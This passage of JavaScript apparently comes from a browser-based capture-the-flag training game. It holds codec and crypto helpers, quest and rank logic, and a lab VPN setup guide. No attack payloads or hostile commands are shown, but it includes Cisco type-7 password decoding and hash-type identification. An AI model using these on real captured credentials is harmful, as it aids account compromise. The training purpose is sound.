        return `HEADER : ${FS_CODEC.b64dec(segs[0])}\nPAYLOAD: ${FS_CODEC.b64dec(segs[1])}${segs[2] ? `\nSIG_B64: ${segs[2]}` : ''}`;
      },
      async hashAll(s) {
        const data = new TextEncoder().encode(String(s));
        const digestHex = async (alg) => {
          const buf = await global.crypto.subtle.digest(alg, data);
          return Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
        };
        const [sha256, sha384, sha512, sha1] = await Promise.all([digestHex('SHA-256'), digestHex('SHA-384'), digestHex('SHA-512'), digestHex('SHA-1')]);
        const md5 = md5HexPure(s);
        return { sha256, sha384, sha512, sha1, md5, crc32: FS_CODEC.crc32Hex(s), adler32: FS_CODEC.adler32Hex(s), fnv1a: FS_CODEC.fnv1aHex(s) };
      },
      async hmacSha256(keyStr, msgStr) {
        const enc = new TextEncoder();
        const k = await global.crypto.subtle.importKey('raw', enc.encode(String(keyStr)), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
        const sig = await global.crypto.subtle.sign('HMAC', k, enc.encode(String(msgStr)));
        return Array.from(new Uint8Array(sig)).map((b) => b.toString(16).padStart(2, '0')).join('');
      },
      async aesEnc(pass, plain) {
        const enc = new TextEncoder();
        const salt = global.crypto.getRandomValues(new Uint8Array(16));
        const iv = global.crypto.getRandomValues(new Uint8Array(12));
        const baseKey = await global.crypto.subtle.importKey('raw', enc.encode(String(pass)), 'PBKDF2', false, ['deriveKey']);
        const aesKey = await global.crypto.subtle.deriveKey({ name: 'PBKDF2', salt, iterations: 100000, hash: 'SHA-256' }, baseKey, { name: 'AES-GCM', length: 256 }, false, ['encrypt']);
        const ct = new Uint8Array(await global.crypto.subtle.encrypt({ name: 'AES-GCM', iv }, aesKey, enc.encode(String(plain))));
        const packed = new Uint8Array(salt.length + iv.length + ct.length);
        packed.set(salt, 0); packed.set(iv, 16); packed.set(ct, 28);
        let bin = ''; packed.forEach((b) => { bin += String.fromCharCode(b); });
        return `FSGCM1:${global.btoa(bin)}`;
      },
      async aesDec(pass, packedStr) {
        const clean = String(packedStr).trim().replace(/^FSGCM1:/i, '');
        const raw = global.atob(clean);
        const bytes = Uint8Array.from(raw, (c) => c.charCodeAt(0));
        if (bytes.length < 30) throw new Error('Invalid AES-256-GCM payload (expected FSGCM1:<base64>).');
        const salt = bytes.slice(0, 16); const iv = bytes.slice(16, 28); const ct = bytes.slice(28);
        const enc = new TextEncoder();
        const baseKey = await global.crypto.subtle.importKey('raw', enc.encode(String(pass)), 'PBKDF2', false, ['deriveKey']);
        const aesKey = await global.crypto.subtle.deriveKey({ name: 'PBKDF2', salt, iterations: 100000, hash: 'SHA-256' }, baseKey, { name: 'AES-GCM', length: 256 }, false, ['decrypt']);
        const pt = await global.crypto.subtle.decrypt({ name: 'AES-GCM', iv }, aesKey, ct);
        return new TextDecoder().decode(pt);
      },
      autoDecode(input) {
        let cur = String(input || '').trim();
        const steps = [];
        const isPrintable = (s) => s && /^[\x20-\x7e\r\n\t]+$/.test(s);
        for (let depth = 0; depth < 8; depth += 1) {
          if (!cur) break;
          if (/^[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]*$/.test(cur)) {
            try { const d = FS_CODEC.jwtdec(cur); steps.push(`Layer ${depth + 1} [JWT]:\n${d}`); break; } catch (_e) { /* skip */ }
          }
          if (/^0[0-9][0-9a-fA-F]{4,}$/.test(cur) && cur.length % 2 === 0 && cur.length <= 64) {
            try { const d = FS_CODEC.cisco7Dec(cur); if (isPrintable(d)) { steps.push(`Layer ${depth + 1} [CISCO-7]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/%[0-9a-fA-F]{2}/.test(cur)) {
            try { const d = FS_CODEC.urldec(cur); if (d !== cur) { steps.push(`Layer ${depth + 1} [URLDEC]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/&(?:#x?[0-9a-f]+|amp|lt|gt|quot|#39);/i.test(cur)) {
            const d = FS_CODEC.htmldec(cur); if (d !== cur) { steps.push(`Layer ${depth + 1} [HTMLDEC]: ${d}`); cur = d; continue; }
          }
          if (/\\u[0-9a-fA-F]{4}|\\x[0-9a-fA-F]{2}/.test(cur)) {
            const d = FS_CODEC.unidec(cur); if (d !== cur) { steps.push(`Layer ${depth + 1} [UNIDEC]: ${d}`); cur = d; continue; }
          }
          if (/^(?:[01]{8}\s*){2,}$/.test(cur)) {
            try { const d = FS_CODEC.bin2txt(cur); if (isPrintable(d)) { steps.push(`Layer ${depth + 1} [BIN2TXT]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/^[.\-\/\s]+$/.test(cur) && /[.\-]{2}/.test(cur)) {
            const d = FS_CODEC.morseDec(cur); if (d && d !== cur) { steps.push(`Layer ${depth + 1} [MORSE]: ${d}`); cur = d; continue; }
          }
          if (/^(?:[0-7]{3}\s+){2,}[0-7]{3}$/.test(cur)) {
            try { const d = FS_CODEC.oct2txt(cur); if (isPrintable(d)) { steps.push(`Layer ${depth + 1} [OCT2TXT]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/^(?:\d{2,3}\s+){2,}\d{2,3}$/.test(cur)) {
            try { const d = FS_CODEC.dec2txt(cur); if (isPrintable(d)) { steps.push(`Layer ${depth + 1} [DEC2TXT]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          const hexOnly = cur.replace(/0x/gi, '').replace(/\s+/g, '');
          if (/^[0-9a-fA-F]{6,}$/.test(hexOnly) && hexOnly.length % 2 === 0 && !/^[0-9]+$/.test(hexOnly) && ![32, 40, 64, 96, 128].includes(hexOnly.length)) {
            try { const d = FS_CODEC.hex2txt(cur); if (isPrintable(d)) { steps.push(`Layer ${depth + 1} [HEX2TXT]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/^[A-Z2-7]{8,}={0,6}$/.test(cur) && cur.length % 8 === 0) {
            try { const d = FS_CODEC.b32dec(cur); if (isPrintable(d) && d.length >= 3) { steps.push(`Layer ${depth + 1} [BASE32]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          if (/^[A-Za-z0-9+/_-]{8,}={0,2}$/.test(cur) && cur.length % 4 === 0) {
            try { const d = FS_CODEC.b64dec(cur); if (isPrintable(d) && d.length >= 3) { steps.push(`Layer ${depth + 1} [BASE64]: ${d}`); cur = d; continue; } } catch (_e) { /* skip */ }
          }
          break;
        }
        steps.push(`--- [INSTANT CIPHER & FORENSIC PREVIEW] ---\n• ROT13   : ${FS_CODEC.rot13(cur)}\n• ROT18   : ${FS_CODEC.rot18(cur)}\n• ROT47   : ${FS_CODEC.rot47(cur)}\n• ATBASH  : ${FS_CODEC.atbash(cur)}\n• REVERSE : ${FS_CODEC.rev(cur)}\n• ENTROPY : ${FS_CODEC.shannonEntropy(cur).toFixed(3)} bits/char`);
        if (/^[0-9a-f]{32,128}$|^\$[1256aby]|^pbkdf2_|^\*[0-9a-f]{40}$/i.test(cur)) {
          steps.push(FS_CODEC.hashIdentify(cur));
        }
        return { steps, finalText: cur };
      }
    };

    /* ==================== UNIFIED QUEST COMPLETION & LIVE-ACTION AUTO-VERIFICATION ENGINE ==================== */
    function completeActiveCtfQuest(targetQuest, viaLabel, rawCmd, isProactive) {
      if (!targetQuest) return false;
      const alreadyDone = ctfQuestState.solvedQuests.includes(targetQuest.id);
      const prevRank = ctfQuestState.rank;
      const nowIso = new Date().toISOString();
      if (!ctfQuestState.startedAt) ctfQuestState.startedAt = nowIso;
      if (!alreadyDone) {
        ctfQuestState.solvedQuests.push(targetQuest.id);
        if (!ctfQuestState.solvedMeta) ctfQuestState.solvedMeta = {};
        ctfQuestState.solvedMeta[targetQuest.id] = { ts: nowIso, via: viaLabel || 'flag' };
        ctfQuestState.xp += targetQuest.xp;
        ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
        if (ctfQuestState.solvedQuests.length >= CTF_QUEST_CHAIN.length && !ctfQuestState.completedAt) {
          ctfQuestState.completedAt = nowIso;
        }
      }
      const rankedUp = ctfQuestState.rank > prevRank;
      const activeBefore = getActiveQuest();
      const shouldHop = !isProactive || (activeBefore && activeBefore.id === targetQuest.id);
      const nextQ = shouldHop
        ? (findNextUnsolvedQuest(targetQuest.tier, targetQuest.num) || findNextUnsolvedQuest('', targetQuest.num))
        : null;
      if (nextQ) ctfQuestState.activeQuestNum = nextQ.num;
      saveCtfQuestState();
      syncCtfLeaderboardProfile();
      playHudSfx('tty-auth-ok');
      reportTerminalProbe(rawCmd || viaLabel, ctfQuestState.rank >= 3 && prevRank < 3 ? 'CHALLENGE_SOLVED' : 'CHALLENGE_STAGE_CLEARED', {
        challengeId: targetQuest.id,
        challengeTopic: targetQuest.title,
        challengeStage: ctfQuestState.rank
      });
      if (viaLabel && viaLabel !== 'flag') {
        printLine(`[⚡ LIVE OPERATION VERIFIED // ${targetQuest.id} • ${targetQuest.category || targetQuest.domain}] Executed: "${rawCmd}"`, 'ok');
        printLine(`[✓ FLAG CAPTURED AUTOMATICALLY] ${(targetQuest.answers && targetQuest.answers[0] || '').toUpperCase()} • +${targetQuest.xp} XP! (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Solved • ${ctfQuestState.xp.toLocaleString()}/${CTF_TOTAL_XP_POOL.toLocaleString()} XP)`, 'ok');
      } else {
        printLine(
          alreadyDone
            ? `[✓ ALREADY SOLVED // ${targetQuest.id}] Permanently marked SOLVED (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp} XP).`
            : `[✓ SOLVED // ${targetQuest.id} • ${targetQuest.tierLabel} • ${targetQuest.category || targetQuest.domain}] +${targetQuest.xp} XP! (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Solved • ${ctfQuestState.xp.toLocaleString()}/${CTF_TOTAL_XP_POOL.toLocaleString()} XP)`,
          'ok'
        );
      }
      if (targetQuest.lesson) {
        printLine(`[CAREER TAKEAWAY] ${targetQuest.lesson}`, 'sys');
      }
      if (rankedUp) {
        const newDef = CTF_RANK_DEFS[ctfQuestState.rank];
        printLine(`[★ RANK ELEVATION ★] Promoted to ${newDef.title}! Unlocked: ${newDef.unlock}`, 'ok');
      }
      if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
      if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();

      const milestoneTwist = !alreadyDone && FS_PLOT_TWISTS.find((t) => t.atSolved === ctfQuestState.solvedQuests.length && !(ctfQuestState.solvedTwists || []).includes(t.id));
      if (milestoneTwist) {
        printPlotTwistAlert(milestoneTwist, true);
      }

      if (ctfQuestState.solvedQuests.length >= CTF_QUEST_CHAIN.length || ctfQuestState.rank >= 9) {
        if (getTerminalRole() !== 'admin' && getTerminalRole() !== 'user') setTerminalRole('user');
        try {
          global.dispatchEvent(new CustomEvent('fs:terminal-auth-changed', {
            detail: { unlocked: isTerminalAuthorized(), fullWorldUnlocked: true, viewerUnlocked: true, role: getTerminalRole() || 'user' }
          }));
        } catch (_e) { /* ignore */ }
        printLine(`[★ CISO GRANDMASTER WHITE-HAT ★] You conquered ALL ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} Arena Missions (${CTF_TOTAL_XP_POOL.toLocaleString()} XP)!`, 'ok');
        printLine('[🌍 FULL WORLD ACCESS UNLOCKED] Real-Time Global Cyber Warfare, Live Attacked Websites, Passive OSINT & 3D Threat Globe are now FULLY OPEN! Type "world" or click the WORLD tab!', 'access');
      } else if (ctfQuestState.rank >= 3 && getTerminalRole() !== 'user' && getTerminalRole() !== 'admin') {
        grantVisitorClearance('Rank 3 Achieved — Sector Mirage & World Preview Unlocked', true);
      } else if (nextQ && !milestoneTwist) {
        const modeTag = nextQ.missionType === 'live-action' ? '⚡ LIVE ACTION (NO FLAG NEEDED)' : '🎯 LAB CTF';
        printLine(`[AUTO-HOP -> ${nextQ.id} // ${nextQ.tierLabel} • ${nextQ.category || nextQ.domain} • ${modeTag} • +${nextQ.xp} XP] ${nextQ.title}`, 'access');
        printLine(`TASK: ${nextQ.prompt}`, 'sys');
        printLine(
          nextQ.missionType === 'live-action'
            ? 'ACTION: Investigate in TTY0 and run the real operational command directly — auto-captures flag!'
            : 'LAB   : Investigate with nmap/dirb/curl/pcap/dig/cat/grep/exiftool/objdump/checksec/codec, then "flag <FS{...}>".',
          'dim'
        );
      }
      return true;
    }

    function tryAutoVerifyLiveAction(rawCmd) {
      const cmdClean = String(rawCmd || '').trim().replace(/\s+/g, ' ');
      if (!cmdClean) return false;
      const activeQ = getActiveQuest();
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const matchesQuest = (q) => {
        if (!q || !Array.isArray(q.actionPatterns) || !q.actionPatterns.length) return false;
        return q.actionPatterns.some((pat) => {
          try { return new RegExp(pat, 'i').test(cmdClean); } catch (_e) { return false; }
        });
      };
      // 1. Check active quest first
      if (activeQ && isQuestUnlocked(activeQ) && !solvedSet.has(activeQ.id) && matchesQuest(activeQ)) {
        return completeActiveCtfQuest(activeQ, 'live-action', cmdClean, false);
      }
      // 2. Check proactive live hardening/remediation for any other unlocked unsolved live-action mission!
      const proactiveQ = CTF_QUEST_CHAIN.find((q) => isQuestUnlocked(q) && !solvedSet.has(q.id) && matchesQuest(q));
      if (proactiveQ) {
        return completeActiveCtfQuest(proactiveQ, 'live-action', cmdClean, true);
      }
      return false;
    }

    function printSingleQuestBrief(q) {
      if (!q) return;
      const solved = ctfQuestState.solvedQuests.includes(q.id);
      const modeTag = q.missionType === 'live-action' ? '⚡ LIVE ACTION' : '🎯 LAB CTF';
      const catTag = q.category || q.domain || 'Misc';
      const feelTag = q.difficultyFeel || 'Tactical';
      printLine('====================================================================', 'dim');
      printLine(`[${q.id} // ${q.tierLabel} (${feelTag}) • ${catTag} • ${modeTag} • +${q.xp} XP] ${q.title}${solved ? ' [✓ SOLVED]' : ''}`, solved ? 'ok' : 'access');
      printLine(`TASK   : ${q.prompt}`, 'sys');
      if (solved) {
        const nextU = findNextUnsolvedQuest('', q.num);
        printLine(`[✓ ALREADY SOLVED — NO NEED TO RETAKE] You already mastered ${q.id} (+${q.xp} XP).${nextU ? ` Type "hop next" to jump to ${nextU.id} (${nextU.title})!` : ''}`, 'ok');
      } else if (q.missionType === 'live-action') {
        printLine(`SOLVE  : Execute the real Linux/Defense command directly in TTY0 (auto-captures flag — NO "flag" needed!) • Hint: "hint" • Hop: "hop next"`, 'ok');
      } else {
        printLine(`SUBMIT : flag <FS{...}>  •  Hint: "hint"  •  Codec Lab: "codec"  •  Notes: "notes"  •  Hop: "hop next"`, 'dim');
      }
      printLine('====================================================================', 'dim');
    }

    function printQuestLadder(filterArg) {
      const raw = String(filterArg || '').trim().toLowerCase();
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const tc = getTierSolvedCounts();
      const active = getActiveQuest();

      let tierFilter = '';
      let pageNum = 1;
      if (['easy', 'normal', 'hard', 'elite'].includes(raw)) {
        tierFilter = raw;
      } else if (raw === 'medium') {
        tierFilter = 'normal';
      } else if (raw === 'live' || raw === 'action' || raw === 'live-action') {
        const liveList = CTF_QUEST_CHAIN.filter((q) => q.missionType === 'live-action');
        printLine(`=== ⚡ LIVE-ACTION TERMINAL MISSIONS (${liveList.length} Direct-Command Operations — NO "flag" needed!) ===`, 'ok');
        liveList.slice(0, 18).forEach((q) => {
          const done = solvedSet.has(q.id);
          const open = isQuestUnlocked(q);
          const b = done ? '[✓]' : (!open ? `[🔒R${q.reqRank}]` : '[⚡]');
          printLine(`  ${b} #${String(q.num).padStart(3, '0')} [${q.tierLabel.padEnd(6)}] [${(q.category || '').padEnd(10)}] ${q.title} (+${q.xp}XP)`, done ? 'ok' : (open ? 'sys' : 'dim'));
        });
        printLine('Jump to any mission: "hop <number>" (e.g. "hop 9" or "hop 21")', 'dim');
        return;
      } else if (/^\d+$/.test(raw)) {
        pageNum = Math.max(1, Number(raw));
      } else if (raw && raw !== 'all') {
        const byDomain = CTF_QUEST_CHAIN.filter((q) => (q.category || '').toLowerCase().includes(raw) || q.domain.toLowerCase().includes(raw) || q.title.toLowerCase().includes(raw));
        if (byDomain.length) {
          printLine(`=== MATCHING CTF MISSIONS ("${raw}" • ${byDomain.length} found) ===`, 'ok');
          byDomain.slice(0, 18).forEach((q) => {
            const done = solvedSet.has(q.id);
            const open = isQuestUnlocked(q);
            const mIcon = q.missionType === 'live-action' ? '⚡' : '🎯';
            const b = done ? '[✓]' : (!open ? `[🔒R${q.reqRank}]` : (active && active.id === q.id ? '[►]' : `[${mIcon}]`));
            printLine(`  ${b} #${String(q.num).padStart(3, '0')} [${q.tierLabel.padEnd(6)}] [${(q.category || q.domain).slice(0, 12).padEnd(12)}] ${q.title} (+${q.xp}XP)`, done ? 'ok' : (open ? 'sys' : 'dim'));
          });
          printLine('Jump to any unlocked quest: "hop <number>" (e.g. "hop 211") • View all 9 categories: "path"', 'dim');
          return;
        }
      }

      const list = tierFilter ? CTF_QUEST_CHAIN.filter((q) => q.tier === tierFilter) : CTF_QUEST_CHAIN;
      const perPage = 10;
      const totalPages = Math.max(1, Math.ceil(list.length / perPage));
      if (!raw && !tierFilter && active) {
        pageNum = Math.min(totalPages, Math.floor((active.num - 1) / perPage) + 1);
      } else {
        pageNum = Math.min(totalPages, pageNum);
      }
      const slice = list.slice((pageNum - 1) * perPage, pageNum * perPage);

      printLine('====================================================================', 'dim');
      printLine(`[${CTF_QUEST_CHAIN.length}-MISSION FS-OS CTF ARENA] ${CTF_RANKS[ctfQuestState.rank]} • ${ctfQuestState.xp.toLocaleString()}/${CTF_TOTAL_XP_POOL.toLocaleString()} XP (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} SOLVED)`, 'ok');
      printLine(`TIERS : EASY ${tc.easy}/${CTF_TIER_TOTALS.easy} (R0) | NORMAL ${tc.normal}/${CTF_TIER_TOTALS.normal} (R2) | HARD ${tc.hard}/${CTF_TIER_TOTALS.hard} (R4) | ELITE ${tc.elite}/${CTF_TIER_TOTALS.elite} (R6)`, 'sys');
      printLine('CATS  : quests web | crypto | forensics | osint | reversing | pwn | stego | misc | mobile | live', 'access');
      printLine(`VIEW  : ${tierFilter ? tierFilter.toUpperCase() : `ALL ${CTF_QUEST_CHAIN.length} MISSIONS`} — Page ${pageNum}/${totalPages} (use "quests <1-${totalPages}>" or "path" for Beginner Path)`, 'dim');
      slice.forEach((q) => {
        const done = solvedSet.has(q.id);
        const open = isQuestUnlocked(q);
        const isCur = active && active.id === q.id;
        const mIcon = q.missionType === 'live-action' ? '⚡LIVE' : '🎯CTF ';
        const badge = done ? '[✓ SOLVED]' : (!open ? `[🔒 R${q.reqRank} ]` : (isCur ? '[► ACTIVE]' : `[${mIcon} ]`));
        printLine(`  ${badge} #${String(q.num).padStart(3, '0')} [${q.tierLabel.padEnd(6)}] [${(q.category || '').slice(0, 10).padEnd(10)}] ${q.title} (+${q.xp}XP)`, done ? 'ok' : (isCur ? 'access' : (open ? 'sys' : 'dim')));
      });
      if (active) {
        printLine(`ACTIVE #${String(active.num).padStart(3, '0')} -> ${active.prompt}`, 'access');
      }
      printLine(`HOP ANYTIME: "hop <1-${CTF_QUEST_CHAIN.length}>" | "hop next" | "path" | "notes" | "tools"`, 'dim');
      printLine('====================================================================', 'dim');
    }

    function tryRunCtfToolkitCommand(cmd, restArgs, cleaned) {
      if (cmd === 'quests' || cmd === 'missions') {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printQuestLadder(restArgs);
        return true;
      }
      if (cmd === 'quest' || cmd === 'hop' || cmd === 'start' || cmd === 'select' || cmd === 'next') {
        playHudSfx('tty-exec');
        const targetArg = cmd === 'next' ? 'next' : String(restArgs || '').trim().toLowerCase();
        if (!targetArg) {
          printSingleQuestBrief(getActiveQuest());
          return true;
        }
        let targetQ = null;
        if (targetArg === 'next' || targetArg === 'random') {
          const cur = getActiveQuest();
          targetQ = findNextUnsolvedQuest('', cur ? cur.num : 0);
          if (!targetQ) {
            printLine(`[ALL UNLOCKED CLEARED] Every unlocked quest is solved! Check "rank" to see your next tier or celebrate ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length}!`, 'ok');
            return true;
          }
        } else if (['easy', 'normal', 'hard', 'elite'].includes(targetArg)) {
          const tierReq = CTF_TIER_META[targetArg]?.reqRank || 0;
          if (ctfQuestState.rank < tierReq) {
            const reqDef = CTF_RANK_DEFS[tierReq];
            playHudSfx('tty-deny');
            printLine(`[TIER SEALED] ${targetArg.toUpperCase()} Tier unlocks at ${reqDef ? reqDef.title : `RANK ${tierReq}`} (${reqDef ? `${reqDef.minSolved} solved & ${reqDef.minXp} XP` : ''}). Current: ${ctfQuestState.solvedQuests.length} solved, ${ctfQuestState.xp} XP.`, 'warn');
            return true;
          }
          targetQ = findNextUnsolvedQuest(targetArg, 0) || CTF_QUEST_CHAIN.find((q) => q.tier === targetArg);
        } else {
          const mNum = targetArg.match(/^(?:ctf-)?0*(\d{1,3})$/);
          if (mNum) {
            const n = Number(mNum[1]);
            targetQ = CTF_QUEST_CHAIN.find((q) => q.num === n) || null;
          }
        }
        if (!targetQ) {
          playHudSfx('tty-deny');
          printLine(`[USAGE] hop <1-${CTF_QUEST_CHAIN.length}> | hop CTF-026 | hop next | hop easy|normal|hard|elite`, 'warn');
          return true;
        }
        if (!isQuestUnlocked(targetQ)) {
          const reqDef = CTF_RANK_DEFS[targetQ.reqRank];
          playHudSfx('tty-deny');
          printLine(`[QUEST SEALED // ${targetQ.id}] ${targetQ.tierLabel} Tier requires ${reqDef ? reqDef.title : `RANK ${targetQ.reqRank}`} (${reqDef ? `${reqDef.minSolved} solved & ${reqDef.minXp} XP` : ''}). Solve more unlocked quests first ("hop next")!`, 'warn');
          return true;
        }
        if (ctfQuestState.solvedQuests.includes(targetQ.id) && targetArg !== 'next' && targetArg !== 'random') {
          const nextU = findNextUnsolvedQuest('', targetQ.num);
          printLine(`[✓ ALREADY SOLVED — NO NEED TO RETAKE] ${targetQ.id} (${targetQ.title}) is permanently marked SOLVED (+${targetQ.xp} XP earned).`, 'ok');
          if (targetQ.lesson) printLine(`[SKILL MASTERED] ${targetQ.lesson}`, 'sys');
          if (nextU) printLine(`[AUTO-SUGGEST] Type "hop next" to jump directly to your next unsolved mission: ${nextU.id} (${nextU.title}).`, 'access');
          return true;
        }
        ctfQuestState.activeQuestNum = targetQ.num;
        saveCtfQuestState();
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printSingleQuestBrief(targetQ);
        if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
        return true;
      }
      if (cmd === 'twist' || cmd === 'incident' || cmd === 'event') {
        const tw = getCurrentPlotTwistObj();
        printPlotTwistAlert(tw, false);
        return true;
      }
      if (cmd === 'sitrep' || cmd === 'story' || cmd === 'campaign') {
        playHudSfx('tty-exec');
        const doneTw = (ctfQuestState.solvedTwists || []).length;
        const nextTw = getCurrentPlotTwistObj();
        printLine('====================================================================', 'dim');
        printLine('🎯 OPERATION: PHANTOM MERIDIAN // REAL-TIME CYBERSECURITY TRAINING ARENA', 'ok');
        printLine(`PROGRESS   : ${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} Missions Solved • ${doneTw}/${FS_PLOT_TWISTS.length} Live Plot Twists Contained`, 'sys');
        printLine(`ACTIVE ACT : ${nextTw ? `${nextTw.act} (${nextTw.id})` : 'ALL 12 LIVE INCIDENTS CONTAINED!'}`, 'access');
        printLine('COMMANDS   : "twist" (Live Plot Twist Incident) | "respond A|B|C" | "quests" | "bounties" | "codec"', 'dim');
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'respond' || cmd === 'contain' || cmd === 'triage-act') {
        const pick = String(restArgs || '').trim().toLowerCase().slice(0, 1);
        const tw = activePlotTwist || getCurrentPlotTwistObj();
        if (!tw) { printLine('[SITREP] No active plot twist right now.', 'dim'); return true; }
        if (!['a', 'b', 'c'].includes(pick)) {
          printLine(`[USAGE] respond A | respond B | respond C  (Type "twist" to review ${tw.id}!)`, 'warn');
          return true;
        }
        if (pick === tw.correct) {
          playHudSfx('tty-auth-ok');
          if (!Array.isArray(ctfQuestState.solvedTwists)) ctfQuestState.solvedTwists = [];
          const firstClear = !ctfQuestState.solvedTwists.includes(tw.id);
          if (firstClear) {
            ctfQuestState.solvedTwists.push(tw.id);
            ctfQuestState.twistBonusXp = Number(ctfQuestState.twistBonusXp || 0) + 150;
            ctfQuestState.xp += 150;
            ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
            saveCtfQuestState();
            if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
          }
          printLine(`[✓ PLOT TWIST CONTAINED // ${tw.id}]${firstClear ? ' +150 BONUS INCIDENT RESPONSE XP!' : ' (VERIFIED REPLAY)'}`, 'ok');
          printLine(`[BLUE-TEAM LESSON] ${tw.winMsg}`, 'sys');
          activePlotTwist = null;
          const nextQ = findNextUnsolvedQuest('', ctfQuestState.activeQuestNum - 1);
          if (nextQ) printLine(`[NEXT MISSION] Resume real-time training with "hop next" (${nextQ.id} — ${nextQ.title})!`, 'access');
        } else {
          playHudSfx('tty-deny');
          printLine(`[⚠ PLOT TWIST ESCALATED // ${tw.id}] ${tw.failMsg}`, 'crit');
        }
        return true;
      }
      if (cmd === 'codec' || cmd === 'decoder' || cmd === 'decryptor' || cmd === 'encryptor' || cmd === 'cryptolab') {
        playHudSfx('open');
        if (terminalUnlocked && !adminArenaMode) toggleAdminArenaMode(true);
        if (typeof openCtfCodecModal === 'function') openCtfCodecModal();
        printLine('[🔐 CODEC & CRYPTO LAB] Built-in offline Encoder, Decoder, Encryptor & Decryptor Workbench opened (25+ ciphers & codecs — zero external browser needed!).', 'ok');
        return true;
      }
      if (cmd === 'arena') {
        if (terminalUnlocked) {
          toggleAdminArenaMode();
        } else {
          playHudSfx('tty-exec');
          printQuestLadder('');
        }
        return true;
      }
      if (cmd === 'wof' || cmd === 'topusers' || cmd === 'halloffame') {
        playHudSfx('open');
        if (terminalUnlocked && !adminArenaMode) {
          setCompanionOpen(true, 'wof');
          fetchAdminWofForDeck();
          printLine('[🏆 TOP USERS & WALL OF FAME] Opened full Admin Top Users, Permanent Founders (WhiteHatDev & TeamWhiteHat) & Challenger Biographies tab.', 'ok');
        } else if (typeof openCtfLeaderboardModal === 'function') {
          openCtfLeaderboardModal();
          printLine('[🏆 WALL OF FAME] Opened Official Wall of Fame & Global Challengers Bulletin.', 'ok');
        }
        return true;
      }
      if (cmd === 'tracks' || cmd === 'domains') {
        playHudSfx('tty-exec');
        const solvedSet = new Set(ctfQuestState.solvedQuests);
        const byDom = new Map();
        CTF_QUEST_CHAIN.forEach((q) => {
          const entry = byDom.get(q.domain) || { total: 0, done: 0 };
          entry.total += 1;
          if (solvedSet.has(q.id)) entry.done += 1;
          byDom.set(q.domain, entry);
        });
        printLine(`CYBERSECURITY CAREER TRACKS (${CTF_QUEST_CHAIN.length} REAL-WORLD CHALLENGES):`, 'ok');
        byDom.forEach((v, dom) => {
          printLine(`  ${dom.padEnd(28)} ${String(v.done).padStart(2)}/${String(v.total).padEnd(2)} solved   (filter: quests ${dom.split(' ')[0].toLowerCase()})`, v.done === v.total ? 'ok' : 'sys');
        });
        return true;
      }
      if (cmd === 'vpn-guide' || cmd === 'vpnguide' || cmd === 'vpn-help') {
        playHudSfx('tty-exec');
        printLine('====================================================================', 'dim');
        printLine('🔐 LAB VPN SETUP GUIDE // FS-OS CYBER-RANGE WIREGUARD & OPENVPN ACCESS', 'ok');
        printLine('  WHY VPN? Ethical FS-OS Cyber-Range VMs (10.10.0.0/16) operate inside', 'sys');
        printLine('  an isolated private training subnet so all lab exercises stay 100% legal & safe.', 'sys');
        printLine('  STEP 1: Generate a split-tunnel config:  "vpn-gen wireguard" OR "vpn-gen openvpn"', 'access');
        printLine('  STEP 2: Inspect [Interface] Address=10.10.24.14/32, DNS=10.10.24.1 &', 'sys');
        printLine('          [Peer] Endpoint=lab-gw.fs.local:51820, AllowedIPs=10.10.0.0/16', 'sys');
        printLine('  STEP 3: On real Linux / CyberDeckOS: chmod 600 /etc/wireguard/wg0.conf && sudo wg-quick up wg0', 'sys');
        printLine('  STEP 4: Connect live right now via: "vpn-connect wg0" (or V-Display -> VPN / WG App!)', 'ok');
        printLine('  STEP 5: Once connected, unlock ALL 12 Virtual Lab VMs ("boxes", "scan lab-vpn-02", or V-Display CyberRange Lab)!', 'ok');
        printLine('  BONUS : Conquer Live VPN & Virtual Lab Missions CTF-201..CTF-210 ("hop 201")!', 'warn');
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'vpn-gen' || cmd === 'vpn-setup') {
        playHudSfx('tty-exec');
        const proto = String(restArgs || '').toLowerCase().includes('open') ? 'openvpn' : 'wireguard';
        if (proto === 'openvpn') {
          printLine('=== [GENERATED CYBER-RANGE OPENVPN PROFILE :: fs-cyberrange.ovpn] ===', 'ok');
          printLine('client', 'sys');
          printLine('dev tun', 'sys');
          printLine('proto udp', 'sys');
          printLine('remote lab-gw.fs.local 1194', 'sys');
          printLine('cipher AES-256-GCM', 'ok');
          printLine('auth SHA256', 'sys');
          printLine('route 10.10.0.0 255.255.0.0', 'access');
          printLine('dhcp-option DNS 10.10.24.1', 'sys');
          printLine('# Bring up on Linux: sudo openvpn --config fs-cyberrange.ovpn', 'dim');
